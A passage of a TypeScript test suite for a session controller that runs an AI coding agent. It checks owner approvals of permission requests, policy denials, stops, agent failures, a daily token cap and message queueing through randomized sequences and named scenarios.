      // The cap of the day is used up now and then, and not for long: a session that cannot start shows little.
      if (roll.chance(0.03)) play.tokensToday = roll.pick([LIMITS.dailyTokenCap, 2 * LIMITS.dailyTokenCap]);
      else if (roll.chance(0.2)) play.tokensToday = roll.pick([0, 10, LIMITS.dailyTokenCap - 1]);
      if (roll.chance(0.1)) flip(world);
      apply(roll.chance(0.8) ? likelyInput(world) : anyInput(world));
    }
    // The agent ends in the end, as the guarantee about permission requests supposes.
    if (play.state.agent === 'opening') apply(opened);
    if (play.state.agent !== 'none') apply(ended);
    if (
      play.state.approvals.length > 0 ||
      [...world.asked.keys()].some((callId) => world.answered.get(callId) !== 1)
    ) {
      fail('answered', 'a call is not answered exactly once at the end of the sequence');
    }
    const missing = lost(world);
    if (missing !== undefined) fail('messages', missing);
  }
  return { failures, seen };
}

describe('any sequence of inputs, in any order', { timeout: 120_000 }, () => {
  let run: ReturnType<typeof playSequences> | undefined;
  /** The sequences are played once, by whichever test asks first. */
  const failure = (property: Property): string | undefined => {
    run ??= playSequences();
    return run.failures.get(property);
  };

  it('never makes reduce throw, change the state it was given or log an error', () => {
    assert.equal(failure('total'), undefined);
  });

  it('keeps the table of stages', () => {
    assert.equal(failure('stages'), undefined);
  });

  it('keeps every other field of the state where the header says it belongs', () => {
    assert.equal(failure('fields'), undefined);
  });

  it('answers every permission request with exactly one permit, at the latest when the agent has ended', () => {
    assert.equal(failure('answered'), undefined);
  });

  it('allows only what the policy allows, or what the owner approved and the policy did not refuse', () => {
    assert.equal(failure('allows'), undefined);
  });

  it('never asks the policy under auto on a machine without automatic mode', () => {
    assert.equal(failure('judge'), undefined);
  });

  it('stores a decision before the agent hears of it', () => {
    assert.equal(failure('stored first'), undefined);
  });

  it('never quotes text that came in inside a log line', () => {
    assert.equal(failure('logs'), undefined);
  });

  it('never sets a timer to a negative or non-finite time, and never leaves a stage that waits for a timer without it', () => {
    assert.equal(failure('timers'), undefined);
  });

  it('tells an open agent the mode its requests are judged under, at the latest when it has opened', () => {
    assert.equal(failure('mode'), undefined);
  });

  it('loses no message on any day: each is handed to an agent once, answers a request, is taken back by the owner or with its thread, is dropped with a project that is gone, or still waits, and only the continue message goes with its conversation', () => {
    assert.equal(failure('messages'), undefined);
  });

  it('says the cap of the day only where a turn would have started, with the number of messages of the owner that wait, the one that asked for a turn among them, keeps the word across a restart wherever a message of the owner is kept, and calls the owner only where nobody asked', () => {
    assert.equal(failure('cap'), undefined);
  });

  it('takes the start of a task back with its first message: nothing that waited with it reaches an agent, and the mode is ask; any other message is taken back alone', () => {
    assert.equal(failure('withdrawn'), undefined);
  });

  it('names the rule of the policy in the record of every decision the policy made, and in no other', () => {
    assert.equal(failure('rules'), undefined);
  });

  it('answers every stop of the owner, unless a shutdown or a lost thread speaks for it, and one that took a message of the owner back also where it meets a shutdown', () => {
    assert.equal(failure('stops'), undefined);
  });

  it('tells the owner how many messages of the owner a stop took back from a session at rest, and that nothing is running only where the stop took none of them', () => {
    assert.equal(failure('dropped'), undefined);
  });

  it('marks a turn as open in the record from the input that begins it to the one that tells the owner how it ended, never at rest, and removes the mark only with that word or at rest in a thread that is gone', () => {
    assert.equal(failure('turns'), undefined);
  });

  it('says with a stop how many waiting messages of the owner the owner took back on the way, all but the first where the task had not begun, and all of them with the death of an agent that had died before the stop came', () => {
    assert.equal(failure('taken'), undefined);
  });

  it('names the messages that were handed to an agent while a turn ran as unread exactly where that turn was cut: with the stop, and with the death of the agent', () => {
    assert.equal(failure('unread'), undefined);
  });

  it('says that a task was cancelled before it began exactly where a stop of the owner left nothing to continue: no turn cut, no message behind, no conversation', () => {
    assert.equal(failure('unbegun'), undefined);
  });

  it('starts nothing for a continue that has nothing to continue and says so, there and nowhere else, and makes the continue message, the one message that carries the mark, only for a session whose record knows a conversation', () => {
    assert.equal(failure('continued'), undefined);
  });

  it('hands the continue message, in front of whatever else it hands over, only to an agent that goes on with a conversation the record knows: one that was opened to resume it, or one that was open with it', () => {
    assert.equal(failure('resumed'), undefined);
  });

  it('counts in every word about messages that are kept exactly the messages of the owner that stay behind, and keeps the word across a restart wherever it counts one', () => {
    assert.equal(failure('kept'), undefined);
  });

  it('leaves no message waiting in a session that comes to rest in a thread that is gone', () => {
    assert.equal(failure('gone'), undefined);
  });

  it('drops what waits in a session at rest that is told that its project is gone and says in one word how many messages of the owner went, kept across a restart exactly where it counts one; nothing starts for it, and a session that is not at rest is told nothing', () => {
    assert.equal(failure('project'), undefined);
  });

  it('meets a project that is gone at rest with messages of the owner waiting, with the continue message alone and with nothing, and in a session that is not at rest', () => {
    run ??= playSequences();
    const { seen } = run;
    for (const where of [
      'dormant, messages waiting',
      'dormant, the continue message alone waiting',
      'dormant, nothing waiting',
      'failed, messages waiting',
      'failed, nothing waiting',
      'not at rest',
    ]) {
      assert.equal(seen.forsaken.has(where), true, `a session was told that its project is gone: ${where}`);
    }
    // No continue message waits for a conversation that is lost, so none goes from there.
    assert.equal(seen.forsaken.has('failed, the continue message alone waiting'), false);
    assert.equal(seen.went.has('with a project that is gone, in dormant'), true);
    assert.equal(seen.uncounted.has('project_gone, as it went with a project that is gone'), true);
  });

  it('goes on by itself when its agent has ended exactly where messages wait and nothing keeps them behind: a shutdown, a lost thread, the cap of the day that closed the agent, or the death of an agent for which the owner did not start afresh', () => {
    assert.equal(failure('onward'), undefined);
  });

  it('draws the control card with the mode the session has: no mode changes without a redraw of a card that stands, a card that was on its way is drawn again when its place is told, and every set_mode that names a mode redraws the card, also where the mode stays as it is', () => {
    assert.equal(failure('header'), undefined);
  });

  it('has effects that fit the state: the activity message, and no call on an agent the session does not have', () => {
    assert.equal(failure('effects'), undefined);
  });

  it('reaches every stage, every effect, every saying and every way an approval and an activity message end', () => {
    run ??= playSequences();
    const { seen } = run;
    assert.equal(seen.inputs >= SEQUENCES * INPUTS_PER_SEQUENCE, true);
    assert.deepEqual([...seen.stages].sort(), [...STAGES].sort());
    const effects: Record<SessionEffect['type'], true> = {
      say: true,
      redraw_control: true,
      approval_outcome: true,
      activity: true,
      activity_done: true,
      slot_request: true,
      slot_release: true,
      agent_open: true,
      agent_send: true,
      agent_set_mode: true,
      agent_stop: true,
      agent_close: true,
      permit: true,
      put_approval: true,
      timer: true,
      usage: true,
      log: true,
    };
    assert.deepEqual([...seen.effects].sort(), Object.keys(effects).sort());
    assert.deepEqual([...seen.sayings].sort(), Object.keys(SAYINGS).sort());
    assert.deepEqual([...seen.decided].sort(), [
      'allowed',
      'approved',
      'cancelled',
      'denied',
      'expired',
      'pending',
      'superseded',
    ]);
    // Both decisions the policy makes for an open approval, and the cap of the day said both to
    // an owner who asked and to one who did not, durably wherever it kept a message of the owner:
    // where an agent opened for the continue message alone, it kept none.
    assert.deepEqual([...seen.ruled].sort(), ['allowed', 'denied']);
    assert.deepEqual([...seen.capped].sort(), [
      'asked, none kept, not durable',
      'asked, some kept, durable',
      'unasked, none kept, not durable',
      'unasked, some kept, durable',
    ]);
    for (const end of [
      'cancelled',
      'interrupted',
      'failed',
      'finished completed',
      'finished interrupted',
      'finished limit',
      'finished failed',
    ]) {
      assert.equal(seen.ended.has(end), true, `an activity message ended as ${end}`);
    }
  });

  it('meets the cap of the day wherever it keeps a message, and the owner taking back a first message wherever one waits', () => {
    run ??= playSequences();
    const { seen } = run;
    for (const where of ['begin in dormant', 'message in dormant', 'message in idle', 'message in closing']) {
      assert.equal(seen.held.has(where), true, `the cap of the day kept a message: ${where}`);
    }
    for (const stage of ['dormant', 'queued', 'opening', 'closing']) {
      for (const how of ['alone', 'with others']) {
        const taken = `the first message ${how}, in ${stage}`;
        assert.equal(seen.retracted.has(taken), true, `the owner took back ${taken}`);
      }
    }
    assert.equal(seen.retracted.has('the first message of a task in automatic mode'), true);
    assert.equal(seen.retracted.has('another message'), true);
    // The sessions went on afterwards: that nothing of a withdrawn start reached an agent means
    // little unless other messages did.
    assert.equal(seen.afterWithdrawal >= 1000, true, `${seen.afterWithdrawal} messages reached an agent`);
  });

  it('meets every way a stop and a death take messages with them, and every place where the word about kept messages is durable or not', () => {
    run ??= playSequences();
    const { seen } = run;
    for (const met of [
      'cancelled before the start alone, when stop in queued',
      'cancelled before the start with other messages, when stop in queued',
      'cancelled before the start alone, when open_failed in opening',
      'cancelled before the start with other messages, when open_failed in opening',
      'cancelled before the start alone, when agent_ended in closing',
      'cancelled before the start with other messages, when agent_ended in closing',
      'stopped for owner, with messages dropped',
      'stopped for shutdown, with messages dropped',
      'stopped for timeout, with messages dropped',
      'stopped for approval_expired, with messages dropped',
      'stopped for owner, with messages unread',
      'stopped for shutdown, with messages unread',
      'stopped for timeout, with messages unread',
      'stopped for approval_expired, with messages unread',
      'a turn that began with several messages was cut, they alone unread',
      'a turn that began with several messages was cut, they and later ones unread',
      'a turn that had been handed messages was being stopped and was ended by the interrupt',
      'a turn that had been handed messages was being stopped and ended by itself and announced no other turn',
      'a turn that had been handed messages was being stopped and ended by itself and announced another turn',
      'died after a fatal event',
      'died after a fatal event, with messages unread',
      'died after a fatal event, with messages dropped',
      'died without a fatal event',
      'died without a fatal event, with messages unread',
      'cannot continue, durable',
      'cannot continue, not durable',
      'an open failed in a thread that is gone, with a message waiting',
    ]) {
      assert.equal(seen.taken.has(met), true, `the sequences met: ${met}`);
    }
    // An end without a fatal event is a death only where no stop was under way: no stop of the
    // owner can have taken anything back before it.
    assert.equal(seen.taken.has('died without a fatal event, with messages dropped'), false);
  });

  it('meets a continue that has nothing to continue wherever a continue acts, on a day like any other and on one whose cap is used up, beside continues that go on', () => {
    run ??= playSequences();
    const { seen } = run;
    for (const stage of ['idle', 'dormant', 'closing']) {
      for (const day of ['a day like any other', 'a day whose cap is used up']) {
        const where = `${stage}, on ${day}`;
        assert.equal(seen.nothing.has(where), true, `a continue found nothing to continue: ${where}`);
      }
    }
    assert.equal(seen.nothing.size, 6);
    // That nothing starts for such a continue means little unless other continues start something.
    assert.equal(seen.continued >= 1000, true, `${seen.continued} continues went on`);
  });

  it('meets the continue message handed to an agent alone and in front of messages of the owner, every way it goes without being handed over, and every word that names a number beside it', () => {
    run ??= playSequences();
    const { seen } = run;
    // That no agent begins a conversation with it means little unless agents are handed it.
    assert.equal(seen.handedAlone >= 300, true, `${seen.handedAlone} agents were handed it alone`);
    assert.equal(seen.handedAhead >= 100, true, `${seen.handedAhead} agents were handed it with more`);
    for (const how of [
      'with the conversation the owner dropped, in dormant',
      'with the conversation the owner dropped, in closing',
      'with the conversation a death lost, in closing',
      'with a stop of the owner, in dormant',
      'with a stop of the owner, in queued',
      'with a stop of the owner, in opening',
      'with a stop of the owner, in closing',
      'with a thread that is gone, in dormant',
      'with a thread that is gone, in closing',
    ]) {
      assert.equal(seen.went.has(how), true, `the continue message went ${how}`);
    }
    // It never waits where a conversation is lost, so it never goes from there.
    assert.deepEqual(
      [...seen.went].filter((how) => how.endsWith('in failed')),
      [],
    );
    for (const said of [
      'stopped, while it waits alone',
      'stopped, while it waits with messages of the owner',
      'agent_died, while it waits alone',
      'agent_died, while it waits with messages of the owner',
      'open_failed, while it waits alone',
      'open_failed, while it waits with messages of the owner',
      'daily_cap, while it waits alone',
      'daily_cap, while it waits with messages of the owner',
      'stopped, as it went with a stop of the owner',
      'waiting_dropped, as it went with a stop of the owner',
      'nothing_running, as it went with a stop of the owner',
      'fresh_start, as it went with the conversation the owner dropped',
    ]) {
      assert.equal(seen.uncounted.has(said), true, `a word that names a number was said: ${said}`);
    }
    // In a conversation that is lost no continue message waits, so that word never stands beside one.
    assert.deepEqual(
      [...seen.uncounted].filter((said) => said.startsWith('cannot_continue')),
      [],
    );
  });

  it('meets an agent that ended after a death with and without a start afresh of the owner for it, a shutdown that has nothing to say but what the owner took back, and a set_mode for a mode that stays as it is, with and without a control card', () => {
    run ??= playSequences();
    const { seen } = run;
    for (const met of [
      'no death, messages waiting: queued',
      'no death, a start afresh, messages waiting: queued',
      'a death, messages waiting: dormant',
      'a death, messages waiting: failed',
      'a death, a start afresh, messages waiting: queued',
      'a death, a start afresh, nothing waiting: dormant',
      'a death, a start afresh, a shutdown, messages waiting: dormant',
      'a death, a start afresh, the cap of the day, messages waiting: dormant',
      'a death, a start afresh, a thread that is gone, messages waiting: dormant',
    ]) {
      assert.equal(seen.left.has(met), true, `an agent ended after ${met}`);
    }
    // A conversation the owner dropped is none that a death can lose.
    assert.deepEqual(
      [...seen.left].filter((met) => met.includes('a start afresh') && met.endsWith(': failed')),
      [],
    );
    for (const when of ['agent_ended', 'open_failed']) {
      const met = `a shutdown that cut no turn and left nothing waiting, when ${when}`;
      assert.equal(seen.taken.has(met), true, `the owner was told what a stop had taken back by ${met}`);
    }
    assert.deepEqual([...seen.asked].sort(), [
      'automatic mode where there is none, a control card',
      'automatic mode where there is none, no control card',
      'the mode the session has, a control card',
      'the mode the session has, no control card',
    ]);
  });

  it('meets a stop of the owner at rest with and without messages waiting, and every way the mark of an open turn comes and goes', () => {
    run ??= playSequences();
    const { seen } = run;
    for (const where of [
      'dormant, messages waiting',
      'failed, messages waiting',
      'dormant, nothing waiting',
      'dormant, the continue message alone waiting',
    ]) {
      assert.equal(
        seen.stoppedAtRest.has(where),
        true,
        `a stop of the owner found a session at rest: ${where}`,
      );
    }
    assert.deepEqual([...seen.marks].sort(), [
      'removed with agent_died',
      'removed with answer',
      'removed with answer, and set again',
      'removed with no_answer',
      'removed with no_answer, and set again',
      'removed with stopped',
      'removed with turn_failed',
      'removed with turn_failed, and set again',
      'removed without a word: the thread is gone',
      'set: begun by the agent',
      'set: behind the turn before',
      'set: handed over',
      'stored as idle with a turn open: the turn in progress, no place of an activity message',
      'stored as idle with a turn open: the turn in progress, the place of an activity message',
      'stored as idle with a turn open: the turn over, no place of an activity message',
    ]);
  });
});

// ----------------------------------------------------------------------------- scenarios

/** The messages that were handed to the agent, in order. */
function sent(effects: readonly SessionEffect[]): string[] {
  return of(effects, 'agent_send').map((effect) => effect.message.id);
}

function waitingIds(play: Play): string[] {
  return play.state.record.waiting.map((waits) => waits.id);
}

/** What `effects` say, in order. */
function said(effects: readonly SessionEffect[]): Saying[] {
  return of(effects, 'say').map((effect) => effect.what);
}

describe('scenarios the design review found', () => {
  it('a second message right after the first, before the agent has reported anything', () => {
    // While the session waits for its slot and its agent, the message waits with the first one.
    const play = queued();
    assert.equal(words(play.send(reply('m-2'))), '-');
    play.send(granted);
    assert.equal(words(play.send(reply('m-3'))), '-');
    assert.deepEqual(waitingIds(play), ['m-1', 'm-2', 'm-3']);
    const handed = play.send(opened);
    assert.equal(
      words(handed),
      'agent_set_mode agent_send agent_send agent_send activity start:turn start:tick',
    );
    assert.deepEqual(sent(handed), ['m-1', 'm-2', 'm-3']);
    assert.deepEqual(waitingIds(play), []);

    // The turn began with the hand-over: the first message began it, and the two behind it
    // reached the agent while it runs. The next message finds the turn, and joins it.
    assert.equal(play.stage, 'running');
    assert.deepEqual(play.state.turn, { ...startTurn(play.now), handed: 2 });
    const joined = play.send(reply('m-4'));
    assert.equal(words(joined), 'agent_send');
    assert.deepEqual(sent(joined), ['m-4']);
    assert.deepEqual(waitingIds(play), []);
    assert.equal(play.stage, 'running');
  });

  it('a message, a stop and an eviction right after a hand-over in idle', () => {
    const handOver = (): Play => {
      const play = idle();
      play.pass(MINUTE);
      const effects = play.send(reply('m-2'));
      assert.equal(words(effects), 'agent_send activity start:turn start:tick stop:idle');
      assert.equal(play.stage, 'running');
      assert.deepEqual(play.state.turn, startTurn(play.now));
      return play;
    };

    const joined = handOver();
    assert.equal(words(joined.send(reply('m-3'))), 'agent_send');
    assert.equal(joined.stage, 'running');

    const stopped = handOver();
    assert.equal(words(stopped.send(stop('owner'))), 'agent_stop stop:turn activity');
    assert.equal(stopped.stage, 'closing');
    assert.deepEqual(stopped.state.stopping, { reason: 'owner', cutTurn: true, dropped: 0 });

    // An eviction is for an agent that is idle. This one has a turn: it stays.
    const evicted = handOver();
    assert.deepEqual(evicted.send(evict), []);
    assert.equal(evicted.stage, 'running');

    // Neither does the idle timer of the turn before close it.
    const timed = handOver();
    assert.deepEqual(timed.send(fire('idle')), []);
    assert.equal(timed.stage, 'running');
  });

  it('stop pressed twice', () => {
    const play = running();
    assert.equal(words(play.send(stop('owner'))), 'agent_stop stop:turn activity');
    const once = play.state;
    // The second press finds a stop under way: nothing is done to the agent, and nothing changes but the time.
    assert.deepEqual(play.send(stop('owner')), []);
    assert.deepEqual(play.state, once);
    assert.deepEqual(play.send(stop('timeout')), []);
    assert.deepEqual(play.state.stopping, { reason: 'owner', cutTurn: true, dropped: 0 });
    const end = play.play(turnEnd('interrupted'), ended);
    assert.equal(
      words(end),
      'done:interrupted stop:tick stop:turn stop:idle stop:turn stop:tick say:stopped slot_release',
    );
    assert.deepEqual(
      of(play.effects, 'say').filter((effect) => effect.what.kind === 'stopped'),
      [
        {
          type: 'say',
          what: { kind: 'stopped', reason: 'owner', undelivered: 0, dropped: 0, unread: 0 },
          durable: true,
          mention: false,
        },
      ],
    );
    assert.equal(of(play.effects, 'agent_stop').length, 1);
    assert.equal(play.stage, 'dormant');
    // A third press, when it is all over, is answered like any stop of nothing.
    assert.equal(words(play.send(stop('owner'))), 'say:nothing_running');
  });

  it('stop while opening, and then the agent opens', () => {
    const play = opening();
    play.send(reply('m-2'));
    assert.deepEqual(play.send(stop('owner')), []);
    // The owner took the task back, and with it what was waiting: the stop remembers how much.
    assert.deepEqual(play.state.stopping, { reason: 'owner', cutTurn: false, dropped: 2 });
    assert.deepEqual(waitingIds(play), []);
    assert.equal(play.stage, 'opening');

    assert.equal(words(play.send(opened)), 'agent_close done:cancelled stop:tick');
    assert.equal(play.stage, 'closing');
    // Nothing of the task ever reached an agent: it was cancelled before it began, with the
    // reply that waited behind its first message.
    assert.equal(
      words(play.send(ended)),
      'stop:idle stop:turn stop:tick say:cancelled_before_start slot_release',
    );
    assert.deepEqual(sayOf(play.effects, 'cancelled_before_start').what, {
      kind: 'cancelled_before_start',
      dropped: 1,
    });
    assert.equal(play.stage, 'dormant');
    assert.equal(play.state.stopping, undefined);
    // Nothing was ever handed to the agent, and its mode was never set.
    assert.deepEqual(of(play.effects, 'agent_send'), []);
    assert.deepEqual(of(play.effects, 'agent_set_mode'), []);
  });

  it('stop while opening, and then the agent cannot be opened instead', () => {
    const play = opening();
    play.send(stop('owner'));
    const effects = play.send({ type: 'open_failed', message: 'no such binary' });
    // The owner is told what was asked for, the task taken back, and not that something failed.
    assert.equal(words(effects), 'done:cancelled stop:tick slot_release say:cancelled_before_start');
    assert.deepEqual(sayOf(effects, 'cancelled_before_start').what, {
      kind: 'cancelled_before_start',
      dropped: 0,
    });
    assert.equal(play.stage, 'dormant');
    assert.equal(play.state.stopping, undefined);

    // A task that goes on with a conversation is told that it stopped, and what the stop dropped.
    const again = new Play(recordOf({ agentSessionId: AGENT_SESSION }));
    again.play(reply('m-2'), granted, reply('m-3'), stop('owner'));
    const stopped = again.send({ type: 'open_failed', message: 'no such binary' });
    assert.equal(words(stopped), 'done:cancelled stop:tick slot_release say:stopped');
    assert.deepEqual(sayOf(stopped, 'stopped').what, {
      kind: 'stopped',
      reason: 'owner',
      undelivered: 0,
      dropped: 2,
      unread: 0,
    });

    // A shutdown keeps the message, and says that it is still there.
    const shutdown = opening();
    shutdown.send(stop('shutdown'));
    assert.deepEqual(waitingIds(shutdown), ['m-1']);
    const down = shutdown.send({ type: 'open_failed', message: 'no such binary' });
    assert.equal(words(down), 'done:interrupted stop:tick slot_release say:stopped');
    assert.deepEqual(sayOf(down, 'stopped'), {
      type: 'say',
      what: { kind: 'stopped', reason: 'shutdown', undelivered: 1, dropped: 0, unread: 0 },
      durable: true,
      mention: true,
    });
    assert.deepEqual(waitingIds(shutdown), ['m-1']);

    // Without a stop the failure itself is told, with the messages that stay behind.
    const plain = opening();
    plain.send(reply('m-2'));
    const failure = plain.send({ type: 'open_failed', message: 'no such binary' });
    assert.equal(words(failure), 'done:failed stop:tick slot_release say:open_failed');
    assert.deepEqual(sayOf(failure, 'open_failed').what, {
      kind: 'open_failed',
      message: 'no such binary',
      undelivered: 2,
    });
    assert.deepEqual(waitingIds(plain), ['m-1', 'm-2']);
    assert.equal(plain.stage, 'dormant');
    // Nothing starts by itself afterwards: the owner continues.
    assert.equal(words(plain.send(resume)), 'slot_request activity');
    assert.deepEqual(waitingIds(plain), ['m-1', 'm-2']);
  });

  it('a reply while a stop is under way', () => {
    const play = stopping();
    // The agent is not sent anything while it is being stopped: the reply waits.
    assert.deepEqual(play.send(reply('m-2')), []);
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.equal(words(play.send(turnEnd('interrupted'))), 'done:interrupted stop:tick stop:turn');
    const effects = play.send(ended);
    // The session goes on with the reply by itself, so the stop names no message left behind.
    assert.equal(
      words(effects),
      'stop:idle stop:turn stop:tick say:stopped slot_release slot_request activity',
    );
    assert.deepEqual(sayOf(effects, 'stopped').what, {
      kind: 'stopped',
      reason: 'owner',
      undelivered: 0,
      dropped: 0,
      unread: 0,
    });
    assert.equal(play.stage, 'queued');
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.equal(play.state.stopping, undefined);

    // It continues the conversation the agent announced.
    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open', resume: AGENT_SESSION }]);
    assert.deepEqual(sent(play.send(opened)), ['m-2']);
    assert.equal(play.stage, 'running');
  });

  it('a reply while a shutdown is under way stays behind, and the owner is told how many', () => {
    const play = running();
    play.send(stop('shutdown'));
    play.send(reply('m-2'));
    const effects = play.send(ended);
    assert.equal(words(effects), 'done:interrupted stop:tick stop:idle stop:turn say:stopped slot_release');
    assert.deepEqual(sayOf(effects, 'stopped').what, {
      kind: 'stopped',
      reason: 'shutdown',
      undelivered: 1,
      dropped: 0,
      unread: 0,
    });
    assert.equal(play.stage, 'dormant');
    assert.deepEqual(waitingIds(play), ['m-2']);
  });

  it('a turn that completes while it is being stopped still says its answer, and nothing else', () => {
    const play = stopping();
    play.send(text('It was done before the stop arrived.'));
    const effects = play.send(completed);
    assert.equal(words(effects), 'done:completed stop:tick stop:turn say:answer');
    assert.deepEqual(sayOf(effects, 'answer'), {
      type: 'say',
      what: { kind: 'answer', text: 'It was done before the stop arrived.', dropped: 0 },
      durable: true,
      mention: false,
    });
    assert.equal(play.stage, 'closing');
    // The stop is still told when the agent has ended.
    assert.deepEqual(said(play.send(ended)), [
      { kind: 'stopped', reason: 'owner', undelivered: 0, dropped: 0, unread: 0 },
    ]);

    // A turn that did not complete says nothing here: the stop says it all.
    for (const end of [
      turnEnd('interrupted'),
      turnEnd('failed', { error: { class: 'server', message: 'no' } }),
    ]) {
      const cut = stopping();
      cut.send(text('Half an answer.'));
      assert.deepEqual(said(cut.send(end)), []);
    }
  });

  it('a fatal event while a stop is under way is part of the stop, and the owner is told that it stopped', () => {
    // A driver kills an agent that does not end its turn in time, and reports that as a fatal event.
    for (const resumable of [true, false]) {
      const play = stopping();
      const died = play.send(fatal(resumable, 'killed after the interrupt'));
      assert.equal(words(died), 'done:failed stop:tick');
      assert.equal(play.state.died, undefined);
      const effects = play.send(ended);
      assert.deepEqual(said(effects), [
        { kind: 'stopped', reason: 'owner', undelivered: 0, dropped: 0, unread: 0 },
      ]);
      assert.equal(play.stage, 'dormant');
    }
  });

  it('a second fatal event does not replace what the first one said', () => {
    const play = running();
    play.play(fatal(true, 'the first word'), fatal(false, 'the second word'), ended);
    assert.deepEqual(sayOf(play.effects, 'agent_died').what, {
      kind: 'agent_died',
      message: 'the first word',
      lost: false,
      undelivered: 0,
      unread: 0,
      dropped: 0,
    });
  });

  it('fatal, then a reply, then agent_ended', () => {
    const play = running();
    play.send(text('half an answer'));
    const died = play.send(fatal(true, 'the process exited with code 1'));
    // Nothing is said yet: the buttons would not work before the agent has ended.
    assert.equal(words(died), 'done:failed stop:tick');
    assert.equal(play.stage, 'closing');
    assert.deepEqual(play.state.died, { message: 'the process exited with code 1', lost: false });
    assert.equal(play.state.turn, undefined);

    assert.deepEqual(play.send(reply('m-2')), []);
    assert.deepEqual(waitingIds(play), ['m-2']);

    const effects = play.send(ended);
    assert.equal(words(effects), 'stop:idle stop:turn stop:tick say:agent_died slot_release');
    assert.deepEqual(sayOf(effects, 'agent_died'), {
      type: 'say',
      what: {
        kind: 'agent_died',
        message: 'the process exited with code 1',
        lost: false,
        undelivered: 1,
        unread: 0,
        dropped: 0,
      },
      durable: true,
      mention: true,
    });
    // Nothing is opened again without the owner: the reply stays behind.
    assert.equal(play.stage, 'dormant');
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.equal(play.state.died, undefined);

    // The owner continues, and what waited is what continues.
    assert.equal(words(play.send(resume)), 'slot_request activity');
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open', resume: AGENT_SESSION }]);
  });

  it('a fatal event that cannot be resumed loses the conversation, and only starting afresh goes on', () => {
    const play = running();
    play.send(fatal(false, 'the transcript is gone'));
    assert.deepEqual(play.state.died, { message: 'the transcript is gone', lost: true });
    play.send(reply('m-2'));
    const effects = play.send(ended);
    assert.equal(words(effects), 'stop:idle stop:turn stop:tick say:agent_died slot_release');
    assert.deepEqual(sayOf(effects, 'agent_died').what, {
      kind: 'agent_died',
      message: 'the transcript is gone',
      lost: true,
      undelivered: 1,
      unread: 0,
      dropped: 0,
    });
    assert.equal(play.stage, 'failed');
    assert.equal(play.state.record.phase, 'failed');

    const more = play.send(reply('m-3'));
    assert.deepEqual(said(more), [{ kind: 'cannot_continue', undelivered: 2 }]);
    assert.deepEqual(said(play.send(resume)), [{ kind: 'cannot_continue', undelivered: 2 }]);
    assert.equal(play.stage, 'failed');

    // Starting afresh forgets the conversation and begins a new one with what waited.
    assert.equal(words(play.send(fresh)), 'slot_request activity');
    assert.equal(play.stage, 'queued');
    assert.equal(play.state.record.agentSessionId, undefined);
    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open' }]);
    assert.deepEqual(sent(play.send(opened)), ['m-2', 'm-3']);
  });

  it('a fatal event without a known conversation loses nothing', () => {
    const play = opening();
    play.send(opened);
    // The agent died before it announced a session: there is no conversation to lose.
    play.play(fatal(false), ended);
    assert.equal(play.stage, 'dormant');
    assert.equal(sayOf(play.effects, 'agent_died').what.lost, false);
  });

  it('a click racing a reply and an expiry for the same approval', () => {
    const answers = (play: Play): [boolean, string][] =>
      of(play.effects, 'permit').map((permit) => [
        permit.decision.allow,
        permit.decision.allow ? '' : permit.decision.message,
      ]);
    const decisions = (play: Play): string[] =>
      of(play.effects, 'put_approval')
        .map((effect) => effect.record.state)
        .filter((state) => state !== 'pending');

    // The click comes first: the reply is then a message for the agent, and the expiry finds nothing.
    const clicked = waiting();
    const id = approvalId(clicked);
    clicked.send(click(id, 'approve'));
    assert.equal(words(clicked.send(reply('m-2', 'go on'))), 'agent_send');
    clicked.pass(LIMITS.approvalTtlMs);
    assert.deepEqual(clicked.send(fire(`expire:${id}`)), []);
    assert.deepEqual(clicked.send(fire(`remind:${id}`)), []);
    assert.deepEqual(decisions(clicked), ['approved']);
    assert.deepEqual(answers(clicked), [[true, '']]);
    assert.equal(clicked.stage, 'running');

    // The reply comes first: the click on the card, which is still there, counts for nothing.
    const replied = waiting();
    const second = approvalId(replied);
    replied.send(reply('m-2', 'do it differently'));
    assert.deepEqual(replied.send(click(second, 'approve')), []);
    replied.pass(LIMITS.approvalTtlMs);
    assert.deepEqual(replied.send(fire(`expire:${second}`)), []);
    assert.deepEqual(decisions(replied), ['superseded']);
    assert.deepEqual(answers(replied), [
      [false, denyMessage({ why: 'answered', text: 'do it differently' })],
    ]);
    assert.equal(replied.stage, 'running');

    // The expiry comes first: the turn is stopped, the click counts for nothing and the reply waits.
    const expired = waiting();
    const third = approvalId(expired);
    expired.pass(LIMITS.approvalTtlMs);
    assert.equal(
      words(expired.send(fire(`expire:${third}`))),
      'decide:expired agent_stop stop:turn activity',
    );
    assert.deepEqual(expired.send(click(third, 'approve')), []);
    assert.deepEqual(expired.send(reply('m-2', 'too late')), []);
    assert.deepEqual(decisions(expired), ['expired']);
    assert.deepEqual(answers(expired), [[false, denyMessage({ why: 'expired' })]]);
    assert.equal(expired.stage, 'closing');
    assert.deepEqual(expired.state.stopping, { reason: 'approval_expired', cutTurn: true, dropped: 0 });
    assert.deepEqual(waitingIds(expired), ['m-2']);
  });

  it('approve when the policy now denies', () => {
    const play = waiting();
    const open = openApproval(play);
    // The request was asked about when it came. Since then the path it names has become protected.
    play.policy = () => ({ verdict: 'deny', rule: 'protected-path' });
    const effects = play.send(click(open.record.id, 'approve'));
    assert.equal(words(effects), 'decide:denied say:policy_denied start:turn activity start:tick');
    // The record says who refused: a click on the decided card is answered from it.
    assert.deepEqual(only(of(effects, 'put_approval'), 'record stored').record, {
      ...open.record,
      state: 'denied',
      resolvedAt: play.now,
      rule: 'protected-path',
    });
    assert.deepEqual(permitOf(effects), {
      type: 'permit',
      callId: open.callId,
      decision: { allow: false, message: denyMessage({ why: 'policy', rule: 'protected-path' }) },
    });
    assert.deepEqual(only(of(effects, 'approval_outcome'), 'outcome'), {
      type: 'approval_outcome',
      refs: [ref(CARD_TS)],
      state: 'denied',
      summary: 'Bash summary',
      rule: 'protected-path',
    });
    assert.deepEqual(said(effects), [{ kind: 'policy_denied', rule: 'protected-path', tool: 'Bash' }]);
    assert.equal(permitLog(effects).fields?.rule, 'protected-path');
    assert.equal(play.stage, 'running');
  });

  it('a switch to automatic with one request the policy allows, one it still asks about and one it denies', () => {
    const play = running();
    play.play(ask(requestOf('Bash')), ask(requestOf('WebFetch')), ask(requestOf('Fickle')));
    const [allowed, asked, denied] = play.state.approvals;
